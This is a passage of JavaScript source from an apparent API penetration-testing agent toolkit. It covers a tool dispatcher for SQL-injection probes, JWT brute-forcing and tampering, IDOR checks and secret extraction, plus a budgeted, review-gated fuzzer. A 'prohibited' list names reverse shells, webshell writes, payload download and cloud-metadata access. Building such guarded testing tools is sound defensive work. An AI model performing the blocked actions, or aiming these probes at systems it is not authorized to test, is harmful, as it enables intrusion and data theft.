    timing: { establishes: '受控条件与耗时的相关性', requires: ['正常抖动、交错有/无短延时与恢复对照', '排除重试、排队、超时、缓存与异步调度；总耗时和请求预算'], insufficient_for: ['单次慢响应确认执行', '进程或租户归属'] },
    version: { establishes: '所见组件/配置及适用性线索', requires: ['实际部署版本/构建与来源', '补丁、配置、可控输入、调用路径及触发条件'], insufficient_for: ['漏洞适用已确认', '线上执行已复现'] }
  };
  return {
    mode: 'plan-only',
    surface,
    channel,
    observation_contract: observations[channel],
    coverage_status: 'pending',
    execution_performed: false,
    authorization_checked: false,
    steps: [...common, ...selected],
    blocked_request: null,
    context_action_signals: blocked ? [blocked] : [],
    context_assessment: 'Keyword hints only: quoted or negated terms do not establish an action or authorization; no target request was attempted.',
    prohibited: ['反弹 shell', '写 WebShell/任意文件', '下载落地', '真实内网/云元数据', '读取他人数据', '创建特权资源', '持续重试或批量投递'],
    network_requests_sent: 0
  };
}

async function executeTool(name, args, extra = {}) {
  if(extra?.signal?.aborted)return {success:false,type:'CancelledBeforeDispatch',executed:false,outcome:'not_executed'};
  if (process.env.LANSU_APITEST_EMBEDDED==='1') {
    const scoped=Boolean(process.env.LANSU_APITEST_TASK_ID || process.env.LANSU_APITEST_SESSION_ID);
    const analysis=new Set(['executionSurfaceInventory','safeExecProbePlan','jwtDecode','codec','diffResponses']);
    if(!scoped && !analysis.has(name)) throw new Error('This tool requires an owned LANSU task or conversation context.');
    const allowed=process.env.LANSU_APITEST_ALLOWED_TOOLS;
    if(allowed && !JSON.parse(allowed).includes(name)) throw new Error('This APITest tool is disabled for the current agent.');
    if(['executeWorkflow','executeServiceChange'].includes(name) && process.env.LANSU_APITEST_HOST_EXECUTION==='disabled') throw new Error('Host Python execution is disabled for this agent. Use structured tools or the isolated session shell.');
  }
  return normalizeLegacyToolResultMetadata(name, await executeRawTool(name, args, extra));
}

async function executeRawTool(name, args, extra = {}) {
  switch (name) {
    case 'businessStateModel':
      return businessStateModel(args);
    case 'validateBusinessTransition':
      return validateBusinessTransition(args);
    case 'auditAuthFlowPolicy':
      return auditAuthFlowPolicy(args);
    case 'validateAuthBoundary':
      return validateAuthBoundary(args);
    case 'executionSurfaceInventory':
      return executionSurfaceInventory(args);
    case 'safeExecProbePlan':
      return safeExecProbePlan(args);
    case 'sendConcurrentRequests':
      return await sendConcurrentRequests(args);
    case 'sqliAutoProbe':
      return await sqliAutoProbe(args);
    case 'sqliProvePoc':
      return await sqliProvePoc(args);
    case 'fuzzApiEndpoints':
      return await fuzzApiEndpoints(args);
    case 'probeEndpoints':
      return await probeEndpoints(args);
    case 'queryPostgres':
      return await queryPostgres(args);
    case 'listPostgresTables':
      return await listPostgresTables(args);
    case 'redisCommand':
      return await redisCommand(args);
    case 'redisKeys':
      return await redisKeys(args);
    case 'redisGet':
      return await redisGet(args);
    case 'queryMySQL':
      return await queryMySQL(args);
    case 'listMySQLTables':
      return await listMySQLTables(args);
    case 'queryMSSQL':
      return await queryMSSQL(args);
    case 'listMSSQLTables':
      return await listMSSQLTables(args);
    case 'mongoFind':
      return await mongoFind(args);
    case 'listMongoCollections':
      return await listMongoCollections(args);
    case 'querySQLite':
      return await querySQLite(args);
    case 'auditParserControls':
      return auditParserControls(args);
    case 'validateParserRegression':
      return validateParserRegression(args);
    case 'listSQLiteTables':
      return await listSQLiteTables(args);
    case 'jwtDecode':
      return await jwtDecode(args);
    case 'jwtSign':
      return await jwtSign(args);
    case 'jwtTamper':
      return await jwtTamper(args);
    case 'jwtBrute':
      return await jwtBrute(args);
    case 'authMatrixTest':
      return await authMatrixTest(args);
    case 'idorProbe':
      return await idorProbe(args);
    case 'httpRaw':
      return await httpRaw(args);
    case 'esSearch':
      return await esSearch(args);
    case 'esIndices':
      return await esIndices(args);
    case 'esRequest':
      return await esRequest(args);
    case 'grpcList':
      return await grpcList(args);
    case 'grpcCall':
      return await grpcCall(args);
    case 'kafkaListTopics':
      return await kafkaListTopics(args);
    case 'kafkaProduce':
      return await kafkaProduce(args);
    case 'kafkaConsume':
      return await kafkaConsume(args);
    case 'amqpPublish':
      return await amqpPublish(args);
    case 'amqpGet':
      return await amqpGet(args);
    case 'mqttPublish':
      return await mqttPublish(args);
    case 'mqttSubscribe':
      return await mqttSubscribe(args);
    case 'graphqlIntrospect':
      return await graphqlIntrospect(args);
    case 'codec':
      return await codec(args);
    case 'extractSecrets':
      return await extractSecrets(args);
    case 'validateClientRegression':
      return validateClientRegression(args);
    case 'diffResponses':
      return await diffResponses(args);
    case 'getSensitiveHits':
      return await getSensitiveHits(args);
    case 'trafficQuery':
      return await trafficQuery(args);
    case 'trafficGet':
      return await trafficGet(args);
    case 'trafficStats':
      return await trafficStats(args);
    case 'getAuditLog':
      return await getAuditLog(args);
    case 'batchExecuteTools':
      return await batchExecuteTools(args,extra);
    case 'recordServiceChange':
    case 'executeServiceChange':
    case 'updateServiceChange':
      return await runServiceChangeTool(name, args, { executeWorkflow: executeWorkflowTool, signal: extra?.signal });
    case 'executeWorkflow':
      return await executeWorkflowTool(args, extra?.signal);
    // WebSocket Tools
    case 'websocket_connect':
      return await websocketConnect(args);
    case 'websocket_send':
      return await websocketSend(args);
    case 'websocket_receive':
      return await websocketReceive(args);
    case 'websocket_list':
      return await websocketList(args);
    case 'websocket_close':
      return await websocketClose(args);
    case 'websocket_status':
      return await websocketStatus(args);
    default:
      throw new Error(`Unknown tool: ${name}`);
  }
}

// HTTP Request Implementation
async function sendHttpRequest(args) {
  const axios = await import('axios');
  const {
    method = 'GET',
    url,
    headers = {},
    params,
    query,
    body,
    contentType,
    followRedirects = true,
    maxRedirects = 5,
    timeout = 30000,
    rateLimit,
    userAgent,
    proxy,
    allowInsecure = false,
    maxBytes = 0
  } = args;

  // 大响应兜底（2026-09-08 崩溃教训）：默认截断 512KB，显式上限 2MB；0/非法值 → 默认
  const effMaxBytes = responseByteLimit(maxBytes);

  if (rateLimit) {
    // rateLimit is "requests per second" — convert to an inter-request delay
    const rps = Number(rateLimit);
    if (Number.isFinite(rps) && rps > 0) {
      await sleep(Math.max(0, 1000 / rps));
    }
  }

  const config = {
    method,
    url,
    headers: {
      ...headers
    },
    params: params || query || undefined,
    followRedirects,
    maxRedirects: followRedirects === false ? 0 : maxRedirects,
    timeout,
    // 绝对时限（防慢滴挂死）：axios 的 timeout 只管 socket 无活动，signal 到点必断
    signal: typeof AbortSignal !== 'undefined' && typeof AbortSignal.timeout === 'function'
      ? AbortSignal.timeout(timeout) : undefined,
    validateStatus: () => true,
    proxy: proxy || undefined,
    httpsAgent: allowInsecure ? new (await import('https')).Agent({ rejectUnauthorized: false }) : undefined
  };

  if (userAgent) {
    config.headers['User-Agent'] = userAgent;
  }

  if (body && ['POST', 'PUT', 'PATCH', 'DELETE'].includes(String(method).toUpperCase())) {
    config.data = body;
    if (contentType) {
      config.headers['Content-Type'] = contentType;
    }
  }

  try {
    const { response, data, truncated, bodyBytes } = await requestBoundedResponse(axios.default, config, effMaxBytes);
    return {
      status: response.status,
      statusText: response.statusText,
      headers: response.headers,
      data,
      ...(truncated ? { truncated: true, bodyBytes, note: `body preview limited to at most ${effMaxBytes} UTF-8 bytes; response incomplete` } : {})
    };
  } catch (error) {
    return safeHttpError(error);
  }
}

// Concurrent Requests
async function sendConcurrentRequests(args) {
  const { requests = [], concurrency = 5, rateLimit } = args;

  const chunks = [];
  for (let i = 0; i < requests.length; i += concurrency) {
    chunks.push(requests.slice(i, i + concurrency));
  }

  const results = [];
  for (const chunk of chunks) {
    const promises = chunk.map(req => sendHttpRequest({ ...req, rateLimit }));
    const chunkResults = await Promise.all(promises);
    results.push(...chunkResults);
  }

  return results;
}

// API Fuzzing: an input comparison, not a vulnerability or business-success oracle.
async function fuzzApiEndpoints(args) {
  const { endpoints = [], payloads = [], fuzzType = 'params' } = args;
  if (!Array.isArray(payloads) || !payloads.length || payloads.some(p => typeof p !== 'string')) return { error: 'Provide nonempty caller-supplied string payloads; this tool ships no built-in payloads.' };
  if (!Array.isArray(endpoints) || !endpoints.length) return { error: 'Provide endpoints with an unchanged original request and selected input locations.' };
  if (!['params', 'headers', 'body', 'path'].includes(fuzzType)) return { error: 'Unsupported fuzzType.' };
  const results = [], endpointResults = [];
  const summary = { requestAttempts: 0, positionsPlanned: 0, positionsAttempted: 0, positionsWithUsableBaseline: 0, positionsCompared: 0, positionsTested: 0, effectiveCoverage: 0, deferredEndpoints: 0 };
  for (const endpoint of endpoints) {
    const rep = { endpoint: endpoint?.path ?? endpoint?.url ?? endpoint?.request?.url ?? '', status: 'not-executed', requestAttempts: 0, positionsPlanned: 0, positionsCompared: 0, effectiveCoverage: 0, positionResults: [] };
    endpointResults.push(rep);
    let prepared;
    try { prepared = prepareFuzzRequest(args, endpoint, fuzzType); }
    catch (error) { rep.status = 'not-executed'; rep.reason = error.message; continue; }
    const { request, positions } = prepared;
    rep.execution = request.execution;
    rep.positionsPlanned = positions.length; summary.positionsPlanned += positions.length;
    if (!positions.length) { rep.reason = 'missing-original-input: supply its actual value, body or exact selector; no invented baseline was sent'; continue; }
    const review = reviewFuzzExecution(request);
    rep.execution = review.execution;
    if (review.deferReason) { rep.status = 'deferred'; rep.reason = review.deferReason; summary.deferredEndpoints++; continue; }
    let requestBudget = review.requestBudget;
    const send = async req => {
      if (rep.requestAttempts >= requestBudget) return null;
      const rps = Number(args.rateLimit ?? 100);
      if (Number.isFinite(rps) && rps > 0) await sleep(1000 / rps);
      rep.requestAttempts++; summary.requestAttempts++;
      const start = Date.now();
      const response = await sendHttpRequest({ ...req, rateLimit: undefined, followRedirects: false, maxRedirects: 0 });
      return { response, ms: Date.now() - start };
    };
    for (const position of positions) {
      const rec = { position: position.label, originalValue: position.value, ...(position.originalText !== undefined ? { originalText: position.originalText } : {}), stage: 'not-executed', verdict: 'UNTESTED', probes: [] };
      rep.positionResults.push(rec);
      if (position.missingOriginal) { rec.reason = 'missing-original-input'; continue; }
      const baseline = await send(request);
      if (!baseline) { rec.reason = 'request-budget-exhausted'; continue; }
      summary.positionsAttempted++;
      const baseText = fuzzBodyText(baseline.response);
      const baseQuality = fuzzResponseQuality(baseline.response, true);
      const expectation = evaluateFuzzBaseline(baseText, endpoint.baselineExpectation);
      rec.baseline = { ...baseline, request: fuzzRequestEvidence(request), responseQuality: baseQuality, expectation };
      if (!baseQuality.usable || expectation.state === 'rejected') {
        rec.stage = 'baseline-rejected'; rec.reason = expectation.state === 'rejected' ? 'normal-business-expectation-not-met' : baseQuality.issues.join(','); continue;
      }
      summary.positionsWithUsableBaseline++;
      rec.stage = 'baseline-usable';
      for (const payload of payloads) {
        let probeRequest;
        try { probeRequest = position.apply(payload); }
        catch (error) { rec.stage = 'position-error'; rec.reason = error.message; break; }
        const variantReview = reviewFuzzVariant(endpoint, request, probeRequest, position);
        if (variantReview.deferReason) {
          rec.stage = 'probe-deferred'; rec.reason = variantReview.deferReason;
          const deferred = { payload, request: fuzzRequestEvidence(probeRequest), execution: variantReview.execution, reason: variantReview.deferReason };
          rec.deferredProbe ??= deferred;
          (rec.deferredProbes ??= []).push(deferred);
          continue;
        }
        probeRequest = { ...probeRequest, execution: variantReview.execution };
        requestBudget = Math.min(requestBudget, variantReview.requestBudget);
        const probe = await send(probeRequest);
        if (!probe) { rec.stage = 'partial-budget'; rec.reason = 'request-budget-exhausted'; break; }
        const text = fuzzBodyText(probe.response), quality = fuzzResponseQuality(probe.response, false);
        const signals = [];
        if (probe.response.error) signals.push('request-error');
        if (probe.response.status >= 500) signals.push(`status-${probe.response.status}`);
        if (payload && text.includes(payload)) signals.push('reflected');
        if (/(SQL syntax|SQLSTATE|ORA-\d{5}|mysql_fetch|SqlException|Traceback \(most recent|stack trace|Fatal error|Warning: )/i.test(text) && !/(SQL syntax|SQLSTATE|ORA-\d{5}|mysql_fetch|SqlException|Traceback \(most recent|stack trace|Fatal error|Warning: )/i.test(baseText)) signals.push('error-signature');
        if (baseText.length > 0 && Math.abs(text.length - baseText.length) / baseText.length > 0.5) signals.push('length-anomaly');
        if (text !== baseText) signals.push('body-changed');
        if (probe.response.status !== baseline.response.status) signals.push(`status-changed-from-${baseline.response.status}`);
        if (probe.ms - baseline.ms > 8000) signals.push('slow-response');
        const result = { endpoint: rep.endpoint, payload, fuzzType, position: position.label, status: probe.response.status, length: text.length, baselineLength: baseText.length, ms: probe.ms, signals, anomaly: signals.length > 0, comparisonUsable: quality.usable, stage: quality.usable ? 'observed' : 'response-incomplete', execution: variantReview.execution, request: fuzzRequestEvidence(probeRequest), response: probe.response, responseQuality: quality };
        results.push(result); rec.probes.push(result);
      }
      const complete = rec.probes.length === payloads.length && rec.probes.every(p => p.comparisonUsable) && rec.stage === 'baseline-usable';
      if (complete) {
        rec.stage = 'comparison-completed'; summary.positionsCompared++; rep.positionsCompared++;
        if (expectation.state === 'matched') { summary.positionsTested++; summary.effectiveCoverage++; rep.effectiveCoverage++; }
      } else if (rec.stage === 'baseline-usable') { rec.stage = 'probe-response-incomplete'; rec.reason = 'one-or-more-probes-unusable'; }
      rec.verdict = rec.probes.some(p => p.signals.length) ? 'SIGNAL' : complete ? 'NO_SIGNAL' : 'UNTESTED';
      rec.coverage = complete && expectation.state === 'matched' ? 'completed-input-comparison-with-verified-baseline' : complete ? 'input-comparison-only' : 'incomplete';
    }
    const stages = rep.positionResults.map(r => r.stage);
    rep.status = stages.every(s => s === 'comparison-completed') ? 'comparison-completed' : stages.every(s => s === 'baseline-rejected') ? 'baseline-rejected' : stages.every(s => s === 'not-executed') ? 'not-executed' : 'partial';
  }
  return { totalTests: results.length, anomalies: results.filter(r => r.anomaly).length, results, summary, endpointResults, note: 'These are input-comparison signals, not confirmed vulnerabilities or exhaustive coverage. effectiveCoverage/positionsTested requires a matched explicit normal-business baselineExpectation and every planned probe to be usable. Without it, positionsCompared only counts completed response comparisons. Caller verifies async state, business effects and controlled-write recovery; signed requests may need per-variant re-signing.' };
}

function fuzzBodyText(response) {
  const data = response?.data;
  return typeof data === 'string' ? data : data === undefined ? '' : JSON.stringify(data);
}

function fuzzRequestEvidence(request) {
  const { execution, proxy, allowInsecure, timeout, maxBytes, ...evidence } = request;
  return evidence;
}

// Reuse the existing business-effect review where available; older copies have a local equivalent.
function reviewFuzzExecution(request) {
  if (typeof reviewProbeExecution === 'function') return reviewProbeExecution(request);
  const execution = request.execution, method = String(request.method || 'GET').toUpperCase();
  const text = value => typeof value === 'string' && value.trim().length > 0;
  let deferReason;
  if (execution?.effect === 'unknown') deferReason = 'Unknown business effect; establish whether repeated requests change state first.';
  else if (execution?.effect === 'query' && !text(execution.basis)) deferReason = 'Query execution requires a concrete repeatability basis.';
  else if (execution?.effect === 'controlled-write' && (!text(execution.basis) || !text(execution.testObject) || !text(execution.recovery) || !Number.isSafeInteger(execution.maxRequests) || execution.maxRequests < 1)) deferReason = 'Controlled write requires basis, an owned/authorized isolated testObject, recovery plan and positive maxRequests; caller verifies restoration.';
  else if (execution && !['query', 'controlled-write', 'unknown'].includes(execution.effect)) deferReason = 'Invalid execution.effect.';
  else if (!execution && (!['GET', 'HEAD', 'OPTIONS'].includes(method) || /(?:^|[/_.-])(?:delete|remove|drop|truncate|create|insert|add|update|edit|set|save|reset|send|publish|submit|pay|order|buy|upload|logout|revoke)(?:[/_.-]|$)/i.test(new URL(request.url).pathname))) deferReason = 'Business effect not established; declare query with basis, or a bounded controlled-write plan. HTTP method alone does not establish read-only behavior.';
  if (!deferReason && execution?.maxRequests !== undefined && (!Number.isSafeInteger(execution.maxRequests) || execution.maxRequests < 1)) deferReason = 'execution.maxRequests must be a positive integer.';
  return { deferReason, requestBudget: execution?.maxRequests ?? Infinity, execution: execution || { effect: 'query-method-candidate', basis: 'Conventional HTTP method only; caller still reviews actual business effects.' } };
}

// A route's query/write evidence does not establish a different route's effect.
// This check uses explicit scope evidence, never a vocabulary of route names.
function reviewFuzzVariant(endpoint, original, probe, position) {
  const originalUrl = new URL(original.url), probeUrl = new URL(probe.url);
  if (originalUrl.origin !== probeUrl.origin) return { deferReason: 'Variant origin changed outside the original endpoint scope.', execution: { effect: 'unknown', basis: 'No matching origin scope.' } };
  if (originalUrl.pathname === probeUrl.pathname) return reviewFuzzExecution(probe);
  const pathReview = endpoint.pathReview;
  const specific = Array.isArray(pathReview?.variants) ? pathReview.variants.find(v => v?.pathname === probeUrl.pathname) : undefined;
  if (specific) {
    if (!specific.execution || !['query', 'controlled-write', 'unknown'].includes(specific.execution.effect)) return { deferReason: 'The new pathname requires its own explicit query or controlled-write execution review.', execution: { effect: 'unknown', basis: 'Incomplete pathname-specific execution review.' } };
    return reviewFuzzExecution({ ...probe, execution: specific.execution });
  }
  const objectId = pathReview?.objectId;
  const scopedObjectId = objectId && Number.isSafeInteger(objectId.segment) && objectId.segment >= 0 &&
    position.label === `path:segment[${objectId.segment}]` &&
    typeof objectId.basis === 'string' && objectId.basis.trim().length > 0 &&
    ['query', 'controlled-write'].includes(original.execution?.effect) &&
    fuzzObjectRouteUnchanged(originalUrl, probeUrl, objectId.segment);
  if (scopedObjectId) return reviewFuzzExecution({ ...probe, execution: original.execution });
  return {
    deferReason: 'Changed pathname has no applicable execution scope: original-route basis cannot authorize a new operation. Provide pathReview.objectId for a known identifier segment in the same explicitly reviewed operation, or pathReview.variants with this exact pathname and separate execution/basis.',
    execution: { effect: 'unknown', basis: 'Original execution evidence covers the original operation only; changed route has not been reviewed.' }
  };
}

function fuzzObjectRouteUnchanged(originalUrl, probeUrl, segment) {
  const before = originalUrl.pathname.split('/'), after = probeUrl.pathname.split('/');
  if (before.length !== after.length || !before[segment] || !after[segment] || before.some((part, index) => index !== segment && part !== after[index])) return false;
  const unambiguousIdentifier = value => {
    let decoded = value;
    for (let depth = 0; depth < 8; depth++) {
      if (decoded === '.' || decoded === '..' || /[\\/]/.test(decoded)) return false;
      if (!/%[a-f0-9]{2}/i.test(decoded)) return true;
      let next; try { next = decodeURIComponent(decoded); } catch { return false; }
      if (next === decoded) return true;
      decoded = next;
    }
    // A deeply encoded value has no established object-ID routing scope.
    return false;
  };
  return unambiguousIdentifier(before[segment]) && unambiguousIdentifier(after[segment]);
}

function fuzzResponseQuality(response, baseline) {
  const issues = [], text = fuzzBodyText(response);
  if (!response || response.error) issues.push('transport-error');
  if (response?.truncated) issues.push('truncated-response');
  if (!Number.isFinite(response?.status)) issues.push('missing-http-status');
  else if (response.status >= 300 && response.status < 400) issues.push('redirect-response');
  else if (response.status === 401 || response.status === 403) issues.push('http-access-refusal');
  else if (response.status >= 400) issues.push('http-error-response');
  else if (baseline && (response.status < 200 || response.status >= 300)) issues.push('baseline-http-error');
  let data; try { data = JSON.parse(text); } catch {}
  const refusal = /(?:^|\b)(?:forbidden|unauthorized|not_?login|not\s+logged\s+in|access[ _-]?denied|permission[ _-]?denied|invalid[ _-]?(?:signature|token)|signature[ _-]?(?:invalid|mismatch)|missing[ _-]?(?:signature|token)|internal[ _-]?error)(?:\b|$)|未登录|无权限|没有权限|禁止访问|签名(?:错误|无效|不匹配)|(?:令牌|凭证)(?:无效|过期)/i;
  const inspect = envelope => {
    if (!envelope || typeof envelope !== 'object' || Array.isArray(envelope)) return;
    for (const key of ['code', 'status', 'statusCode', 'errorCode', 'resultCode']) {
      const value = envelope[key];
      if ([401, 403, '401', '403'].includes(value) || (typeof value === 'string' && refusal.test(value))) issues.push('business-refusal');
    }
    for (const key of ['message', 'msg', 'error', 'error_description']) if (typeof envelope[key] === 'string' && refusal.test(envelope[key])) issues.push('business-refusal');
    if (envelope.success === false || envelope.ok === false || (baseline && envelope.error)) issues.push('business-error');
  };
  inspect(data); inspect(data?.error);
  if (!data && refusal.test(text.trim()) && text.length < 512) issues.push('business-refusal');
  return { usable: !issues.length, issues: [...new Set(issues)], businessAccess: issues.includes('business-refusal') ? 'denied-signal' : 'unknown' };
}

function evaluateFuzzBaseline(text, expectation) {
  if (expectation === undefined) return { state: 'not-declared' };
  if (!expectation || typeof expectation !== 'object') return { state: 'rejected', reason: 'invalid-expectation' };
  let checked = false;
  if (Object.hasOwn(expectation, 'textIncludes')) {
    checked = true;
    if (typeof expectation.textIncludes !== 'string' || !expectation.textIncludes || !text.includes(expectation.textIncludes)) return { state: 'rejected', reason: 'text-expectation-not-met' };
  }
  if (Object.hasOwn(expectation, 'jsonPath') || Object.hasOwn(expectation, 'equals')) {
    checked = true;
    if (!Array.isArray(expectation.jsonPath) || !Object.hasOwn(expectation, 'equals')) return { state: 'rejected', reason: 'json-expectation-incomplete' };
    let value; try { value = JSON.parse(text); } catch { return { state: 'rejected', reason: 'response-not-json' }; }
    for (const segment of expectation.jsonPath) {
      if (value === null || typeof value !== 'object' || !Object.hasOwn(value, segment)) return { state: 'rejected', reason: 'json-path-missing' };
      value = value[segment];
    }
    if (JSON.stringify(value) !== JSON.stringify(expectation.equals)) return { state: 'rejected', reason: 'json-expectation-not-met' };
  }
  return checked ? { state: 'matched' } : { state: 'rejected', reason: 'empty-expectation' };
}

function fuzzMergeHeaders(...sources) {
  const headers = {};
  for (const source of sources) for (const [key, value] of Object.entries(source || {})) {
    const existing = Object.keys(headers).find(k => k.toLowerCase() === key.toLowerCase());
    if (existing) delete headers[existing];
    Object.defineProperty(headers, key, { value, writable: true, configurable: true, enumerable: true });
  }
  return headers;
}

// Locate one raw query/form pair; untouched bytes and duplicate parameters stay unchanged.
function fuzzUrlEncodedPositions(raw) {
  const positions = []; let offset = 0;
  const decode = value => { try { return decodeURIComponent(value.replace(/\+/g, ' ')); } catch { return value; } };
  for (const pair of raw.split('&')) {
    const equal = pair.indexOf('='), name = decode(equal < 0 ? pair : pair.slice(0, equal));
    if (pair) positions.push({ name, value: decode(equal < 0 ? '' : pair.slice(equal + 1)), start: offset, end: offset + pair.length, encodedName: equal < 0 ? pair : pair.slice(0, equal) });
    offset += pair.length + 1;
  }
  return positions;
}

// Token spans preserve whitespace, large numeric literals and unrelated JSON fields exactly.
function fuzzJsonPositions(raw) {
  JSON.parse(raw);
  const leaves = []; let at = 0;
  const whitespace = () => { while (/\s/.test(raw[at] || '') && at < raw.length) at++; };
  const stringEnd = () => { at++; while (at < raw.length) { const ch = raw[at++]; if (ch === '\\') at++; else if (ch === '"') break; } };
  const visit = segments => {
    whitespace(); const start = at;
    if (raw[at] === '{') {
      at++; whitespace();
      while (raw[at] !== '}') {
        const keyStart = at; stringEnd(); const key = JSON.parse(raw.slice(keyStart, at)); whitespace(); at++;
        visit([...segments, key]); whitespace(); if (raw[at] !== ',') break; at++; whitespace();
      }
      at++;
    } else if (raw[at] === '[') {
      at++; whitespace(); let index = 0;
      while (raw[at] !== ']') { visit([...segments, index++]); whitespace(); if (raw[at] !== ',') break; at++; whitespace(); }
      at++;
    } else {
      if (raw[at] === '"') stringEnd(); else while (at < raw.length && !/[\s,}\]]/.test(raw[at])) at++;
      const originalText = raw.slice(start, at);
      leaves.push({ segments, start, end: at, originalText, value: JSON.parse(originalText) });
    }
  };
  visit([]); return leaves;
}

function prepareFuzzRequest(args, endpoint, fuzzType) {
  if (!endpoint || typeof endpoint !== 'object') throw new Error('Endpoint must be an object.');
  const source = { ...endpoint, ...(endpoint.request || {}) };
  let url = source.url || `${args.baseUrl || ''}${endpoint.path || ''}`;
  new URL(url);
  const headers = fuzzMergeHeaders(args.headers, endpoint.headers, endpoint.request?.headers);
  const request = { method: String(source.method || 'GET').toUpperCase(), url, headers, body: source.body, contentType: source.contentType, execution: source.execution, timeout: source.timeout ?? args.timeout ?? 10000, maxBytes: source.maxBytes ?? args.maxBytes, allowInsecure: source.allowInsecure ?? args.allowInsecure ?? false, proxy: source.proxy ?? args.proxy };
  if (!Number.isSafeInteger(request.timeout) || request.timeout < 1) throw new Error('timeout must be a positive integer.');
  if (request.body !== undefined && typeof request.body !== 'string') {
    request.body = JSON.stringify(request.body);
    if (!request.contentType && !Object.keys(headers).some(k => k.toLowerCase() === 'content-type')) request.contentType = 'application/json';
  }
  // sendHttpRequest cannot transmit bodies with these methods; never silently drop a captured body.
  if (request.body !== undefined && request.body !== '' && !['POST', 'PUT', 'PATCH', 'DELETE'].includes(request.method)) throw new Error('Original body cannot be replayed by sendHttpRequest for this method; use a supported exact request transport.');
  const hashAt = url.indexOf('#'), hash = hashAt < 0 ? '' : url.slice(hashAt);
  url = hashAt < 0 ? url : url.slice(0, hashAt);
  const queryAt = url.indexOf('?'), prefix = queryAt < 0 ? url : url.slice(0, queryAt);
  let rawQuery = queryAt < 0 ? '' : url.slice(queryAt + 1);
  const appendQuery = (name, value) => { rawQuery += `${rawQuery ? '&' : ''}${encodeURIComponent(name)}=${encodeURIComponent(String(value))}`; };
  const queryValues = endpoint.request?.params || source.query;
  for (const [name, value] of Object.entries(queryValues || {})) for (const scalar of Array.isArray(value) ? value : [value]) {
    if (scalar !== null && typeof scalar === 'object') throw new Error('Nested query objects require a complete captured URL, not a guessed serializer.');
    appendQuery(name, scalar ?? '');
  }
  const selectors = Array.isArray(endpoint.params) ? endpoint.params : [];
  for (const selector of selectors) {
    const name = typeof selector === 'string' ? selector : selector?.name;
    const explicit = typeof selector === 'object' && Object.hasOwn(selector, 'value') ? selector.value : endpoint.baselineValue;
    if (typeof name === 'string' && explicit !== undefined && !fuzzUrlEncodedPositions(rawQuery).some(p => p.name === name)) appendQuery(name, explicit);
  }
  if (!rawQuery && !selectors.length && endpoint.baselineValue !== undefined && fuzzType === 'params') appendQuery('q', endpoint.baselineValue);
  request.url = `${prefix}${rawQuery || queryAt >= 0 ? '?' + rawQuery : ''}${hash}`;
  const positions = [];
  const withBody = body => {
    const nextHeaders = fuzzMergeHeaders(headers);
    for (const key of Object.keys(nextHeaders)) if (key.toLowerCase() === 'content-length') delete nextHeaders[key];
    return { ...request, headers: nextHeaders, body };
  };
  const selected = (name, occurrence) => !selectors.length || selectors.some(s => (typeof s === 'string' ? s === name : s?.name === name && (s.occurrence === undefined || s.occurrence === occurrence)));
  if (fuzzType === 'params') {
    const occurrences = new Map();
    for (const pos of fuzzUrlEncodedPositions(rawQuery)) {
      const occurrence = occurrences.get(pos.name) || 0; occurrences.set(pos.name, occurrence + 1);
      if (selected(pos.name, occurrence)) positions.push({ label: `query:${pos.name}[${occurrence}]`, value: pos.value, apply: value => ({ ...request, url: `${prefix}?${rawQuery.slice(0, pos.start)}${pos.encodedName}=${encodeURIComponent(value)}${rawQuery.slice(pos.end)}${hash}` }) });
    }
    for (const selector of selectors) {
      const name = typeof selector === 'string' ? selector : selector?.name;
      const occurrence = typeof selector === 'object' ? selector.occurrence : undefined;
      if (typeof name !== 'string') throw new Error('Each params selector must be a name or {name,value?,occurrence?}.');
      if (occurrence !== undefined && (!Number.isSafeInteger(occurrence) || occurrence < 0)) throw new Error('Query occurrence must be a nonnegative integer.');
      const available = occurrences.get(name) || 0;
      if (!available || (occurrence !== undefined && occurrence >= available)) positions.push({ label: `query:${name}[${occurrence ?? 0}]`, value: null, missingOriginal: true });
    }
  } else if (fuzzType === 'headers') {
    const requestedName = endpoint.headerName || 'X-Fuzz';
    const name = Object.keys(headers).find(k => k.toLowerCase() === requestedName.toLowerCase()) || requestedName;
    positions.push({ label: `header:${name}`, value: headers[name] ?? null, apply: value => ({ ...request, headers: fuzzMergeHeaders(headers, { [name]: value }) }) });
  } else if (fuzzType === 'body') {
    if (!['POST', 'PUT', 'PATCH', 'DELETE'].includes(request.method)) throw new Error('Body fuzzing requires a method whose body can be replayed; no method is changed implicitly.');
    if (Object.keys(headers).some(k => k.toLowerCase() === 'content-encoding' && !/^identity$/i.test(String(headers[k])))) throw new Error('Encoded original body requires an exact encoding-aware transport.');
    if (request.body === undefined && endpoint.baselineValue !== undefined) {
      request.body = JSON.stringify({ [endpoint.bodyField || 'q']: endpoint.baselineValue }); request.contentType = 'application/json';
    }
    if (typeof request.body !== 'string' || !request.body) return { request, positions };
    const raw = request.body, contentType = String(request.contentType || headers[Object.keys(headers).find(k => k.toLowerCase() === 'content-type')] || '').toLowerCase();
    if (contentType.includes('json') || /^\s*[{[]/.test(raw)) {
      for (const pos of fuzzJsonPositions(raw)) {
        const match = endpoint.bodyPath ? JSON.stringify(pos.segments) === JSON.stringify(endpoint.bodyPath) : endpoint.bodyField !== undefined ? pos.segments.length === 1 && pos.segments[0] === endpoint.bodyField : true;
        if (match) positions.push({ label: `json:${JSON.stringify(pos.segments)}`, value: pos.value, originalText: pos.originalText, apply: value => withBody(raw.slice(0, pos.start) + JSON.stringify(value) + raw.slice(pos.end)) });
      }
    } else if (contentType.includes('x-www-form-urlencoded')) {
      const occurrences = new Map();
      for (const pos of fuzzUrlEncodedPositions(raw)) {
        const occurrence = occurrences.get(pos.name) || 0; occurrences.set(pos.name, occurrence + 1);
        if (endpoint.bodyField === undefined || endpoint.bodyField === pos.name) positions.push({ label: `form:${pos.name}[${occurrence}]`, value: pos.value, apply: value => withBody(raw.slice(0, pos.start) + pos.encodedName + '=' + encodeURIComponent(value) + raw.slice(pos.end)) });
      }
    } else throw new Error('Body input format is not safely selectable; supply JSON/form contentType and original body.');
  } else if (fuzzType === 'path') {
    const parsed = new URL(request.url), segments = parsed.pathname.split('/');
    if (endpoint.pathSegment !== undefined) {
      const index = endpoint.pathSegment;
      if (!Number.isSafeInteger(index) || index < 0 || index >= segments.length || segments[index] === '') throw new Error('pathSegment must identify an existing nonempty pathname.split("/") segment.');
      positions.push({ label: `path:segment[${index}]`, value: segments[index], apply: value => { const next = new URL(request.url), parts = segments.slice(); parts[index] = encodeURIComponent(value); next.pathname = parts.join('/'); return { ...request, url: next.toString() }; } });
    } else positions.push({ label: 'path:append', value: '', apply: value => { const next = new URL(request.url); next.pathname += encodeURIComponent(value); return { ...request, url: next.toString() }; } });
  }
  return { request, positions };
}

